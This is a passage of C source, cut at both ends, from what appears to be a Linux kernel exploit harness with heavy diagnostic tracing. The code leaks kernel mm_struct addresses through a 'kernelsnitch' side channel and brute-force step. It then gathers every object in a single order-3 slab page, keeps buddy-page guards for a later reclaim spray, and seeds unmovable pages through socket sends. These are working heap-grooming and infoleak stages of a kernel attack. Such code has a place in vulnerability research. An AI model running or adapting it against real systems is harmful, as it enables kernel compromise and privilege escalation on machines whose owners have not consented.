            (unsigned long long)(mm_diag_now_ms() - setup_started));
#endif

#if RMG_DIAG_CONTROLLED_MM_TRACE_ACTIVE
    uint64_t child_started = mm_diag_now_ms();
#endif
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("mmcollect-child-create", scan_attempt, pass);
#endif
#if RMG_DIAG_CONTROLLED_MM_TRACE_ACTIVE
    cpu_set_t allowed_cpus;
    CPU_ZERO(&allowed_cpus);
    int affinity_ok = sched_getaffinity(0, sizeof(allowed_cpus),
                                        &allowed_cpus) == 0;
    unsigned long long affinity_mask = 0;
    int allowed_count = 0;
    if (affinity_ok) {
      for (int cpu = 0; cpu < CPU_SETSIZE; cpu++) {
        if (!CPU_ISSET(cpu, &allowed_cpus))
          continue;
        allowed_count++;
        if (cpu < 64)
          affinity_mask |= 1ULL << cpu;
      }
    }
    pr_info("mmcollect fork-enter attempt=%d pass=%d parent_cpu=%d affinity_ok=%d allowed_count=%d mask=%016llx\n",
            scan_attempt, pass, sched_getcpu(), affinity_ok, allowed_count,
            affinity_mask);
#endif
#if RMG_DIAG_CONTROLLED_MM_TIMING_TRACE
    uint64_t child_started_ns = controlled_mm_timing_now_ns();
    stage_started_ns = child_started_ns;
#endif
    pid_t child = clone_leak_child();
#if RMG_DIAG_CONTROLLED_MM_TIMING_TRACE
    clone_us = controlled_mm_timing_lap_us(&stage_started_ns);
#endif
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("mmcollect-child-created", child, scan_attempt);
#endif
#if RMG_DIAG_CONTROLLED_MM_TRACE_ACTIVE
    pr_info("mmcollect stage=child-created attempt=%d pass=%d pid=%d elapsed_ms=%llu\n",
            scan_attempt, pass, child,
            (unsigned long long)(mm_diag_now_ms() - child_started));
#endif
#if RMG_DIAG_CONTROLLED_MM_TRACE_ACTIVE
    uint64_t memfd_started = mm_diag_now_ms();
#endif
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("mmcollect-memfd-open", scan_attempt, pass);
#endif
#if RMG_DIAG_CONTROLLED_MM_TIMING_TRACE
    stage_started_ns = controlled_mm_timing_now_ns();
#endif
    int fd = open_memfd(child);
#if RMG_DIAG_CONTROLLED_MM_TIMING_TRACE
    memfd_us = controlled_mm_timing_lap_us(&stage_started_ns);
#endif
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("mmcollect-memfd-ready", fd, scan_attempt);
#endif
#if RMG_DIAG_CONTROLLED_MM_TRACE_ACTIVE
    pr_info("mmcollect stage=memfd-open attempt=%d pass=%d pid=%d fd=%d elapsed_ms=%llu\n",
            scan_attempt, pass, child, fd,
            (unsigned long long)(mm_diag_now_ms() - memfd_started));
#endif
    int status = 0;
    pid_t waited;
#if RMG_DIAG_CONTROLLED_MM_TIMING_TRACE
    stage_started_ns = controlled_mm_timing_now_ns();
#endif
#if RMG_DIAG_CONTROLLED_MM_TRACE_ACTIVE
    uint64_t wait_started = mm_diag_now_ms();
    uint64_t heartbeat_at = 15000;
    int child_timed_out = 0;
    for (;;) {
      waited = waitpid(child, &status, WNOHANG);
      if (waited == child || (waited < 0 && errno != EINTR))
        break;
      uint64_t elapsed = mm_diag_now_ms() - wait_started;
      if (elapsed >= heartbeat_at) {
        pr_info("mmcollect stage=child-wait attempt=%d pass=%d pid=%d elapsed_ms=%llu state=%d\n",
                scan_attempt, pass, child, (unsigned long long)elapsed,
                ks->state);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
        rmg_diag_checkpoint("mmcollect-child-wait", scan_attempt, elapsed);
#endif
        heartbeat_at += 15000;
      }
      if (elapsed >= RMG_DIAG_MM_CHILD_TIMEOUT_MS) {
        child_timed_out = 1;
        break;
      }
      usleep(100000);
    }
#else
    do {
      waited = waitpid(child, &status, 0);
    } while (waited < 0 && errno == EINTR);
#endif
#if RMG_DIAG_CONTROLLED_MM_TIMING_TRACE
    wait_us = controlled_mm_timing_lap_us(&stage_started_ns);
    child_span_us = controlled_mm_timing_elapsed_us(child_started_ns);
#endif

#if RMG_DIAG_CONTROLLED_MM_TRACE_ACTIVE
    if (child_timed_out) {
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
      rmg_diag_checkpoint("mmcollect-child-timeout", scan_attempt,
                          mm_diag_now_ms() - wait_started);
#endif
      pr_warning("mmcollect stage=child-timeout attempt=%d pass=%d pid=%d elapsed_ms=%llu\n",
                 scan_attempt, pass, child,
                 (unsigned long long)(mm_diag_now_ms() - wait_started));
      kill(child, SIGKILL);
      while (waitpid(child, NULL, 0) < 0 && errno == EINTR) {}
#if RMG_DIAG_CONTROLLED_MM_IMMEDIATE_CLOSE
      controlled_mm_immediate_close("immediate-timeout", scan_attempt, fd,
                                    NULL);
#else
      close(fd);
#endif
      ks->state = KERNELSNITCH_MM_NOT_FOUND;
      kernelsnitch_cleanup(ks);
      ks = NULL;
      mm_diag_active = 0;
      return -2;
    }
    pr_info("mmcollect stage=child-reaped attempt=%d pass=%d pid=%d wait=%d status=%d elapsed_ms=%llu collisions=%d\n",
            scan_attempt, pass, child, waited, status,
            (unsigned long long)(mm_diag_now_ms() - wait_started),
            ks->state == KERNELSNITCH_COLLISIONS_FOUND);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("mmcollect-child-reaped", scan_attempt, status);
#endif
#endif

#if RMG_DIAG_CONTROLLED_MM_TIMING_TRACE
    int wait_ok = waited == child && WIFEXITED(status) &&
                  WEXITSTATUS(status) == 0;
    int collision_found = 0;
    if (wait_ok) {
      stage_started_ns = controlled_mm_timing_now_ns();
      collision_found = kernelsnitch_found_collisions(ks);
      collision_us = controlled_mm_timing_lap_us(&stage_started_ns);
    }
    timing_wait_ok = wait_ok;
    timing_collision_ok = collision_found;
    if (!wait_ok || !collision_found) {
#else
    if (waited != child || !WIFEXITED(status) || WEXITSTATUS(status) ||
        !kernelsnitch_found_collisions(ks)) {
#endif
#if RMG_DIAG_CONTROLLED_MM_TRACE_ACTIVE
      pr_warning("mmcollect stage=collision-failed attempt=%d pass=%d wait=%d status=%d errno=%d\n",
                 scan_attempt, pass, waited, status, errno);
#endif
#if RMG_DIAG_CONTROLLED_MM_IMMEDIATE_CLOSE
      controlled_mm_immediate_close("immediate-miss", scan_attempt, fd,
                                    NULL);
#else
      close(fd);
#endif
      ks->state = KERNELSNITCH_MM_NOT_FOUND;
#if RMG_DIAG_CONTROLLED_MM_TIMING_TRACE
      stage_started_ns = controlled_mm_timing_now_ns();
#endif
      kernelsnitch_cleanup(ks);
#if RMG_DIAG_CONTROLLED_MM_TIMING_TRACE
      cleanup_us = controlled_mm_timing_lap_us(&stage_started_ns);
#endif
      ks = NULL;
#if RMG_DIAG_CONTROLLED_MM_TIMING_TRACE
      controlled_mm_timing_checkpoint(
          scan_attempt, pass, timing_hinted, setup_us, clone_us, memfd_us,
          wait_us, child_span_us, collision_us, hint_match_us, brute_force_us,
          cleanup_us,
          controlled_mm_timing_elapsed_us(pass_started_ns), timing_wait_ok,
          timing_collision_ok, -1);
#endif
      if (current_hint) {
        current_hint = 0;
        continue;
      }
      return -1;
    }

    if (current_hint) {
#if RMG_DIAG_CONTROLLED_MM_TRACE_ACTIVE
      uint64_t match_started = mm_diag_now_ms();
#endif
#if RMG_DIAG_CONTROLLED_MM_TIMING_TRACE
      stage_started_ns = controlled_mm_timing_now_ns();
#endif
      ks->mm_struct = controlled_match_mm_page(ks, current_hint);
#if RMG_DIAG_CONTROLLED_MM_TIMING_TRACE
      hint_match_us = controlled_mm_timing_lap_us(&stage_started_ns);
#endif
      ks->found = ks->mm_struct != (uintptr_t)-1;
      ks->state = ks->found ? KERNELSNITCH_MM_FOUND
                            : KERNELSNITCH_MM_NOT_FOUND;
#if RMG_DIAG_CONTROLLED_MM_TRACE_ACTIVE
      pr_info("mmcollect stage=hint-match attempt=%d pass=%d found=%d elapsed_ms=%llu\n",
              scan_attempt, pass, (int)ks->found,
              (unsigned long long)(mm_diag_now_ms() - match_started));
#endif
    } else {
#if RMG_DIAG_CONTROLLED_MM_TRACE_ACTIVE
      uint64_t brute_started = mm_diag_now_ms();
      pr_info("mmcollect stage=bruteforce-start attempt=%d pass=%d\n",
              scan_attempt, pass);
#endif
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
      rmg_diag_checkpoint("mmcollect-bruteforce-start", scan_attempt, pass);
#endif
#if RMG_DIAG_CONTROLLED_MM_TIMING_TRACE
      stage_started_ns = controlled_mm_timing_now_ns();
#endif
      kernelsnitch_bruteforce(ks);
#if RMG_DIAG_CONTROLLED_MM_TIMING_TRACE
      brute_force_us = controlled_mm_timing_lap_us(&stage_started_ns);
#endif
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
      rmg_diag_checkpoint("mmcollect-bruteforce-done", scan_attempt, pass);
#endif
#if RMG_DIAG_CONTROLLED_MM_TRACE_ACTIVE
      pr_info("mmcollect stage=bruteforce-done attempt=%d pass=%d elapsed_ms=%llu found=%d\n",
              scan_attempt, pass,
              (unsigned long long)(mm_diag_now_ms() - brute_started),
              ks->mm_struct != (uintptr_t)-1);
#endif
    }

    uintptr_t mm = ks->mm_struct;
#if RMG_DIAG_CONTROLLED_MM_TIMING_TRACE
    stage_started_ns = controlled_mm_timing_now_ns();
#endif
    kernelsnitch_cleanup(ks);
#if RMG_DIAG_CONTROLLED_MM_TIMING_TRACE
    cleanup_us = controlled_mm_timing_lap_us(&stage_started_ns);
#endif
    ks = NULL;
#if RMG_DIAG_CONTROLLED_MM_TRACE_ACTIVE
    mm_diag_active = 0;
#endif
#if RMG_DIAG_CONTROLLED_MM_TIMING_TRACE
    controlled_mm_timing_checkpoint(
        scan_attempt, pass, timing_hinted, setup_us, clone_us, memfd_us,
        wait_us, child_span_us, collision_us, hint_match_us, brute_force_us,
        cleanup_us,
        controlled_mm_timing_elapsed_us(pass_started_ns), timing_wait_ok,
        timing_collision_ok, mm != (uintptr_t)-1 ? fd : -1);
#endif
    if (mm != (uintptr_t)-1) {
      *mm_out = mm;
      return fd;
    }

#if RMG_DIAG_CONTROLLED_MM_IMMEDIATE_CLOSE
    controlled_mm_immediate_close("immediate-unmatched", scan_attempt, fd,
                                  NULL);
#else
    close(fd);
#endif
    if (current_hint) {
      current_hint = 0;
      continue;
    }
    return -1;
  }
  return -1;
}

#ifndef CONTROLLED_RECLAIM_SCAN_MAX
#define CONTROLLED_RECLAIM_SCAN_MAX 192
#endif
#define CONTROLLED_RECLAIM_GROUPS 32
#define CONTROLLED_RECLAIM_TRIGGER_SLABS 24

/* Collect every object in one real mm_struct slab. If its order-3 buddy is
 * already among the tracked groups, retain one object there as a merge guard.
 * The guard is opportunistic: physical buddy pairs are too sparse to require
 * one, so the reclaim spray must also cover buddy-merged higher orders. */
static int controlled_collect_mm_slab(
    const char *caller, uintptr_t *base_out, int target_fds[],
    int *buddy_guard_fd_out, uintptr_t *buddy_base_out) {
  const size_t batch = ORDER3_SIZE / MM_STRUCT_SZ;
  uintptr_t bases[CONTROLLED_RECLAIM_GROUPS] = {0};
  size_t counts[CONTROLLED_RECLAIM_GROUPS] = {0};
  int *fds = malloc(CONTROLLED_RECLAIM_GROUPS * batch * sizeof(*fds));
  unsigned char *seen = calloc(CONTROLLED_RECLAIM_GROUPS * batch, 1);
  int *opaque = malloc(CONTROLLED_RECLAIM_SCAN_MAX * sizeof(*opaque));
  if (!fds || !seen || !opaque) {
    free(fds);
    free(seen);
    free(opaque);
    return 0;
  }
  for (size_t i = 0; i < CONTROLLED_RECLAIM_GROUPS * batch; i++)
    fds[i] = -1;
  for (size_t i = 0; i < batch; i++)
    target_fds[i] = -1;
  *buddy_guard_fd_out = -1;
  *buddy_base_out = 0;

  size_t group_count = 0;
  size_t opaque_count = 0;
  size_t selected = CONTROLLED_RECLAIM_GROUPS;
  size_t guard_group = CONTROLLED_RECLAIM_GROUPS;
  uintptr_t hint = 0;
  int cpu_count = (int)sysconf(_SC_NPROCESSORS_ONLN);
#if RMG_DIAG_CONTROLLED_MM_TRACE_ACTIVE
  uint64_t scan_started = mm_diag_now_ms();
#endif
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint_text("mmcollect-scan-caller", 0, 0, caller);
  rmg_diag_checkpoint("mmcollect-scan-start", 0, 0);
#endif
  pr_info("mmcollect caller=%s stage=scan-start\n", caller);

  pin_to_core(0);
  for (int attempt = 1;
       attempt <= CONTROLLED_RECLAIM_SCAN_MAX &&
       selected == CONTROLLED_RECLAIM_GROUPS;
       attempt++) {
#if RMG_DIAG_CONTROLLED_MM_TRACE_ACTIVE
    uint64_t scan_elapsed = mm_diag_now_ms() - scan_started;
    if (scan_elapsed >= RMG_DIAG_MM_SCAN_TIMEOUT_MS) {
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
      rmg_diag_checkpoint("mmcollect-scan-timeout", scan_elapsed, attempt);
#endif
      pr_warning("mmcollect stage=scan-timeout elapsed_ms=%llu attempt=%d groups=%zu\n",
                 (unsigned long long)scan_elapsed, attempt, group_count);
      break;
    }
#endif
    uintptr_t mm = 0;
#if RMG_DIAG_CONTROLLED_MM_TRACE_ACTIVE
    uint64_t leak_started = mm_diag_now_ms();
    pr_info("mmcollect stage=leak-start attempt=%d hinted=%d groups=%zu\n",
            attempt, hint != 0, group_count);
#endif
    int fd = controlled_leak_mm(cpu_count, hint, &mm, attempt);
#if RMG_DIAG_CONTROLLED_MM_TRACE_ACTIVE
    pr_info("mmcollect stage=leak-done attempt=%d fd=%d elapsed_ms=%llu\n",
            attempt, fd,
            (unsigned long long)(mm_diag_now_ms() - leak_started));
#endif
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    if (attempt == 1 || attempt % 8 == 0 || fd >= 0)
      rmg_diag_checkpoint(fd >= 0 ? "mmcollect-leak" : "mmcollect-scan",
                          attempt, group_count);
#endif
    if (fd == -2) {
      pr_warning("controlled mm collection stopped after diagnostic child timeout attempt=%d\n",
                 attempt);
      break;
    }
    if (fd < 0) {
#if RMG_DIAG_CONTROLLED_MM_TRACE_ACTIVE
      pr_info("mmcollect stage=leak-miss attempt=%d hint=%d\n",
              attempt, hint != 0);
#endif
      continue;
    }

    uintptr_t base = mm & ~(ORDER3_SIZE - 1);
    size_t slot = (mm - base) / MM_STRUCT_SZ;
    if (slot >= batch || base < DIRECT_MAP_BASE || base >= DIRECT_MAP_END) {
#if RMG_DIAG_CONTROLLED_MM_TRACE_ACTIVE
      pr_warning("mmcollect candidate-rejected attempt=%d mm=%016zx base=%016zx slot=%zu batch=%zu cpu=%d\n",
                 attempt, mm, base, slot, batch, sched_getcpu());
#endif
      close(fd);
      hint = 0;
      continue;
    }

    size_t group = CONTROLLED_RECLAIM_GROUPS;
    for (size_t i = 0; i < group_count; i++) {
      if (bases[i] == base) {
        group = i;
        break;
      }
    }
    if (group == CONTROLLED_RECLAIM_GROUPS &&
        group_count < CONTROLLED_RECLAIM_GROUPS) {
      group = group_count++;
      bases[group] = base;
#if RMG_DIAG_CONTROLLED_MM_TRACE_ACTIVE
      pr_info("mmcollect page-new attempt=%d group=%zu base=%016zx hint=%016zx cpu=%d\n",
              attempt, group, base, hint, sched_getcpu());
#endif
    } else if (group != CONTROLLED_RECLAIM_GROUPS) {
#if RMG_DIAG_CONTROLLED_MM_TRACE_ACTIVE
      pr_info("mmcollect page-reuse attempt=%d group=%zu base=%016zx hint=%016zx cpu=%d\n",
              attempt, group, base, hint, sched_getcpu());
#endif
    }
    if (group == CONTROLLED_RECLAIM_GROUPS) {
#if RMG_DIAG_CONTROLLED_MM_TRACE_ACTIVE
      pr_warning("mmcollect page-limit attempt=%d base=%016zx groups=%zu cpu=%d\n",
                 attempt, base, group_count, sched_getcpu());
#endif
      close(fd);
      hint = 0;
      continue;
    }

    size_t index = group * batch + slot;
    if (seen[index]) {
#if RMG_DIAG_CONTROLLED_MM_TRACE_ACTIVE
      pr_info("mmcollect slot-duplicate attempt=%d group=%zu mm=%016zx base=%016zx slot=%zu count=%zu/%zu cpu=%d\n",
              attempt, group, mm, base, slot, counts[group], batch,
              sched_getcpu());
#endif
      if (opaque_count < CONTROLLED_RECLAIM_SCAN_MAX)
        opaque[opaque_count++] = fd;
      else
        close(fd);
      hint = 0;
      continue;
    }

    seen[index] = 1;
    fds[index] = fd;
    counts[group]++;
#if RMG_DIAG_CONTROLLED_MM_TRACE_ACTIVE
    pr_info("mmcollect slot-new attempt=%d group=%zu mm=%016zx base=%016zx slot=%zu count=%zu/%zu hint=%016zx cpu=%d\n",
            attempt, group, mm, base, slot, counts[group], batch, hint,
            sched_getcpu());
    struct mm_slabinfo scan_info = {0};
    int scan_info_ok = read_mm_slabinfo(&scan_info);
    pr_info("mmcollect cache stage=after-candidate attempt=%d ok=%d active=%lu objects=%lu candidate_count=%zu base=%016zx slot=%zu\n",
            attempt, scan_info_ok, scan_info.active_objs, scan_info.num_objs,
            counts[group], base, slot);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("mmcollect-cache-candidate", attempt,
                        scan_info.active_objs);
#endif
#endif
    hint = counts[group] < batch ? base : 0;
    if (counts[group] == 1 || counts[group] % 8 == 0 ||
        counts[group] == batch) {
      pr_info("controlled mm group attempt=%d base=%016zx slot=%zu count=%zu/%zu\n",
              attempt, base, slot, counts[group], batch);
    }

    if (counts[group] == batch) {
      selected = group;
      *base_out = bases[group];
      uintptr_t buddy = bases[group] ^ ORDER3_SIZE;
      for (size_t candidate = 0; candidate < group_count; candidate++) {
        if (candidate != group && counts[candidate] > 0 &&
            bases[candidate] == buddy) {
          guard_group = candidate;
          *buddy_base_out = buddy;
          pr_info("controlled mm optional buddy guard target=%016zx buddy=%016zx buddy_objs=%zu\n",
                  *base_out, buddy, counts[candidate]);
          break;
        }
      }
    }
  }

  for (size_t group = 0; group < group_count; group++) {
    for (size_t slot = 0; slot < batch; slot++) {
      int fd = fds[group * batch + slot];
      if (fd < 0)
        continue;
      if (group == selected) {
        target_fds[slot] = fd;
      } else if (group == guard_group && *buddy_guard_fd_out < 0) {
        *buddy_guard_fd_out = fd;
      } else {
        close(fd);
      }
    }
  }
  for (size_t i = 0; i < opaque_count; i++)
    close(opaque[i]);

#if RMG_DIAG_MM_SCAN_OCCUPANCY_TRACE
  size_t occupancy_bins[6] = {0};
  size_t occupied_slots = 0;
  size_t max_occupied_slots = 0;
  for (size_t group = 0; group < group_count; group++) {
    size_t count = counts[group];
    occupied_slots += count;
    if (count > max_occupied_slots)
      max_occupied_slots = count;
    if (count == 0)
      occupancy_bins[0]++;
    else if (count < 8)
      occupancy_bins[1]++;
    else if (count < 16)
      occupancy_bins[2]++;
    else if (count < 24)
      occupancy_bins[3]++;
    else if (count < batch)
      occupancy_bins[4]++;
    else
      occupancy_bins[5]++;
  }
  char occupancy_text[192];
  snprintf(occupancy_text, sizeof(occupancy_text),
           "slots=%zu,max=%zu,opaque=%zu,b0=%zu,b1_7=%zu,b8_15=%zu,"
           "b16_23=%zu,b24_partial=%zu,bfull=%zu",
           occupied_slots, max_occupied_slots, opaque_count,
           occupancy_bins[0], occupancy_bins[1], occupancy_bins[2],
           occupancy_bins[3], occupancy_bins[4], occupancy_bins[5]);
  pr_info("mmcollect scan occupancy groups=%zu slots=%zu max=%zu "
          "opaque=%zu bins=%zu,%zu,%zu,%zu,%zu,%zu\n",
          group_count, occupied_slots, max_occupied_slots, opaque_count,
          occupancy_bins[0], occupancy_bins[1], occupancy_bins[2],
          occupancy_bins[3], occupancy_bins[4], occupancy_bins[5]);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint_text("mmcollect-scan-occupancy", group_count,
                           selected != CONTROLLED_RECLAIM_GROUPS,
                           occupancy_text);
#endif
#if RMG_DIAG_MM_SCAN_GROUP_OCCUPANCY_TRACE
  char group_occupancy_text[224];
  size_t group_occupancy_len = 0;
  int group_occupancy_complete = 1;
  group_occupancy_text[0] = '\0';
  for (size_t group = 0; group < group_count; group++) {
    size_t remaining = sizeof(group_occupancy_text) - group_occupancy_len;
    int appended = snprintf(group_occupancy_text + group_occupancy_len,
                            remaining, "%s%zu:%zu", group ? "," : "",
                            group, counts[group]);
    if (appended < 0 || (size_t)appended >= remaining) {
      group_occupancy_complete = 0;
      break;
    }
    group_occupancy_len += (size_t)appended;
  }
  if (group_occupancy_complete) {
    pr_info("mmcollect group occupancy groups=%zu index:slots=%s\n",
            group_count, group_occupancy_text);
    rmg_diag_checkpoint_text("mmcollect-group-occupancy", group_count,
                             selected != CONTROLLED_RECLAIM_GROUPS,
                             group_occupancy_text);
  } else {
    pr_warning("mmcollect group occupancy truncated groups=%zu bytes=%zu\n",
               group_count, group_occupancy_len);
    rmg_diag_checkpoint_text("mmcollect-group-occupancy-truncated",
                             group_count, group_occupancy_len,
                             group_occupancy_text);
  }
#endif
#endif

  free(opaque);
  free(seen);
  free(fds);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("mmcollect-scan-end", group_count,
                      selected != CONTROLLED_RECLAIM_GROUPS);
  rmg_diag_checkpoint_text("mmcollect-scan-caller-end", group_count,
                           selected != CONTROLLED_RECLAIM_GROUPS, caller);
#endif
  pr_info("mmcollect caller=%s stage=scan-end groups=%zu selected=%d\n",
          caller, group_count, selected != CONTROLLED_RECLAIM_GROUPS);
  return selected != CONTROLLED_RECLAIM_GROUPS;
}

static void controlled_seed_order3_pages(void) {
  int sv[2] = {-1, -1};
  unsigned char *buf = malloc(SKB_SEND_SIZE);
  if (!buf || socketpair(AF_UNIX, SOCK_STREAM, 0, sv) != 0) {
    free(buf);
    return;
  }
  memset(buf, 0x53, SKB_SEND_SIZE);
  int sndbuf = 8 << 20;
  setsockopt(sv[0], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
  int flags = fcntl(sv[0], F_GETFL, 0);
  if (flags >= 0)
    fcntl(sv[0], F_SETFL, flags | O_NONBLOCK);
  struct iovec iov = {
    .iov_base = buf,
    .iov_len = SKB_SEND_SIZE,
  };
  struct msghdr msg;
  memset(&msg, 0, sizeof(msg));
  msg.msg_iov = &iov;
  msg.msg_iovlen = 1;

  pin_to_core(0);
  int sent = 0;
  for (int i = 0; i < 128; i++) {
    if (sendmsg(sv[0], &msg, MSG_DONTWAIT) <= 0)
      break;
    sent++;
  }
  close(sv[0]);
  close(sv[1]);
  free(buf);
  for (int i = 0; i < 4; i++)
    sched_yield();
  pr_info("controlled order-3 UNMOVABLE seed sends=%d/128\n", sent);
}

int collect_controlled_mm_slab_page(
    const char *caller, uintptr_t *base_out, int target_fds[],
    int *buddy_guard_fd_out, uintptr_t *buddy_base_out) {
  controlled_seed_order3_pages();
  return controlled_collect_mm_slab(caller, base_out, target_fds,
                                    buddy_guard_fd_out, buddy_base_out);
}

#if RMG_DIAG_CONTROLLED_MM_IMMEDIATE_CLOSE
#ifndef RMG_DIAG_CONTROLLED_MM_CONTROL_ATTEMPTS
#define RMG_DIAG_CONTROLLED_MM_CONTROL_ATTEMPTS 69
#endif

static int run_mm_immediate_close_control(void) {
  int cpu_count = (int)sysconf(_SC_NPROCESSORS_ONLN);
  size_t attempts = 0;
  size_t matched_fd_returns = 0;
  int child_timed_out = 0;
  int scan_timed_out = 0;
  uint64_t started = mm_diag_now_ms();
  mm_diag_immediate_close_count = 0;
  mm_diag_immediate_close_failures = 0;

  mm_diag_resource_checkpoint("mmcollect-resource-before");
  struct mm_slabinfo slab_before = {0};
  int slab_before_ok = read_mm_slabinfo(&slab_before);
  rmg_diag_checkpoint("mmcollect-cache-before", slab_before.active_objs,
                      slab_before.num_objs);
  rmg_diag_checkpoint("mmcollect-immediate-close-start", 0,
                      RMG_DIAG_CONTROLLED_MM_CONTROL_ATTEMPTS);
  rmg_diag_checkpoint("mmcollect-scan-start", 0, 0);

  controlled_seed_order3_pages();
  pin_to_core(0);

  for (int attempt = 1;
       attempt <= RMG_DIAG_CONTROLLED_MM_CONTROL_ATTEMPTS; attempt++) {
    uint64_t elapsed = mm_diag_now_ms() - started;
    if (elapsed >= RMG_DIAG_MM_SCAN_TIMEOUT_MS) {
      scan_timed_out = 1;
      rmg_diag_checkpoint("mmcollect-scan-timeout", elapsed, attempt);
      break;
    }

    uintptr_t mm = 0;
    int fd = controlled_leak_mm(cpu_count, 0, &mm, attempt);
    attempts = (size_t)attempt;
    if (fd == -2) {
      child_timed_out = 1;
      break;
    }

    if (fd >= 0) {
      int close_errno = 0;
      int close_result = controlled_mm_immediate_close(
          "immediate-match", (size_t)attempt, fd, &close_errno);
      matched_fd_returns++;
      char details[128];
      snprintf(details, sizeof(details),
               "fd=%d,close_result=%d,close_errno=%d,close_events=%zu",
               fd, close_result, close_errno,
               mm_diag_immediate_close_count);
      rmg_diag_checkpoint_text("mmcollect-immediate-close", attempt,
                               mm_diag_immediate_close_failures, details);
    } else if (attempt == 1 || attempt % 8 == 0) {
      rmg_diag_checkpoint("mmcollect-immediate-close-progress", attempt,
                          mm_diag_immediate_close_count);
    }
  }

  rmg_diag_checkpoint("mmcollect-scan-end", attempts,
                      mm_diag_immediate_close_count);

  mm_diag_resource_checkpoint("mmcollect-resource-after-close");
  struct mm_slabinfo slab_after = {0};
  int slab_after_ok = read_mm_slabinfo(&slab_after);
  rmg_diag_checkpoint("mmcollect-cache-after", slab_after.active_objs,
                      slab_after.num_objs);

  char summary[160];
  snprintf(summary, sizeof(summary),
           "planned=%d,attempts=%zu,matched_fd_returns=%zu,close_events=%zu,"
           "close_failures=%zu,child_timeout=%d,scan_timeout=%d,"
           "before_ok=%d,after_ok=%d",
           RMG_DIAG_CONTROLLED_MM_CONTROL_ATTEMPTS, attempts,
           matched_fd_returns, mm_diag_immediate_close_count,
           mm_diag_immediate_close_failures, child_timed_out, scan_timed_out,
           slab_before_ok, slab_after_ok);
  rmg_diag_checkpoint_text("mmcollect-immediate-close-done", attempts,
                           mm_diag_immediate_close_count, summary);
  pr_info("mmcollect immediate-close result attempts=%zu matched_fd_returns=%zu close_events=%zu close_failures=%zu child_timeout=%d scan_timeout=%d elapsed_ms=%llu\n",
          attempts, matched_fd_returns, mm_diag_immediate_close_count,
          mm_diag_immediate_close_failures, child_timed_out, scan_timed_out,
          (unsigned long long)(mm_diag_now_ms() - started));

  return attempts == RMG_DIAG_CONTROLLED_MM_CONTROL_ATTEMPTS &&
                 !child_timed_out && !scan_timed_out &&
                 !mm_diag_immediate_close_failures
             ? 1
             : 0;
}

#if RMG_DIAG_CONTROLLED_MM_MATCH_HINTS
static int run_mm_immediate_close_hint_control(void) {
  const size_t batch = ORDER3_SIZE / MM_STRUCT_SZ;
  uintptr_t bases[CONTROLLED_RECLAIM_GROUPS] = {0};
  size_t counts[CONTROLLED_RECLAIM_GROUPS] = {0};
  unsigned char seen[CONTROLLED_RECLAIM_GROUPS *
                     (ORDER3_SIZE / MM_STRUCT_SZ)] = {0};
  size_t group_count = 0;
  size_t attempts = 0;
  size_t candidate_returns = 0;
  size_t accepted_slots = 0;
  size_t duplicate_slots = 0;
  int child_timed_out = 0;
  int scan_timed_out = 0;
  size_t selected = CONTROLLED_RECLAIM_GROUPS;
  uintptr_t hint = 0;
  int cpu_count = (int)sysconf(_SC_NPROCESSORS_ONLN);
  uint64_t started = mm_diag_now_ms();
  mm_diag_immediate_close_count = 0;
  mm_diag_immediate_close_failures = 0;

  mm_diag_resource_checkpoint("mmcollect-resource-before");
  struct mm_slabinfo slab_before = {0};
  int slab_before_ok = read_mm_slabinfo(&slab_before);
  rmg_diag_checkpoint("mmcollect-cache-before", slab_before.active_objs,
                      slab_before.num_objs);
  rmg_diag_checkpoint("mmcollect-hint-control-start", 0,
                      CONTROLLED_RECLAIM_SCAN_MAX);
  rmg_diag_checkpoint("mmcollect-scan-start", 0, 0);

  controlled_seed_order3_pages();
  pin_to_core(0);

  for (int attempt = 1;
       attempt <= CONTROLLED_RECLAIM_SCAN_MAX &&
       selected == CONTROLLED_RECLAIM_GROUPS;
       attempt++) {
    uint64_t elapsed = mm_diag_now_ms() - started;
    if (elapsed >= RMG_DIAG_MM_SCAN_TIMEOUT_MS) {
      scan_timed_out = 1;
      rmg_diag_checkpoint("mmcollect-scan-timeout", elapsed, attempt);
      break;
    }

    uintptr_t mm = 0;
    int fd = controlled_leak_mm(cpu_count, hint, &mm, attempt);
    attempts = (size_t)attempt;
    if (fd == -2) {
      child_timed_out = 1;
      break;
    }
    if (fd < 0)
      continue;
    candidate_returns++;

    uintptr_t base = mm & ~(ORDER3_SIZE - 1);
    size_t slot = (mm - base) / MM_STRUCT_SZ;
    if (slot >= batch || base < DIRECT_MAP_BASE || base >= DIRECT_MAP_END) {
      controlled_mm_immediate_close("hint-invalid", (size_t)attempt, fd,
                                    NULL);
      hint = 0;
      continue;
    }

    size_t group = CONTROLLED_RECLAIM_GROUPS;
    for (size_t i = 0; i < group_count; i++) {
      if (bases[i] == base) {
        group = i;
        break;
      }
    }
    if (group == CONTROLLED_RECLAIM_GROUPS &&
        group_count < CONTROLLED_RECLAIM_GROUPS) {
      group = group_count++;
      bases[group] = base;
    }
    if (group == CONTROLLED_RECLAIM_GROUPS) {
      controlled_mm_immediate_close("hint-group-limit", (size_t)attempt,
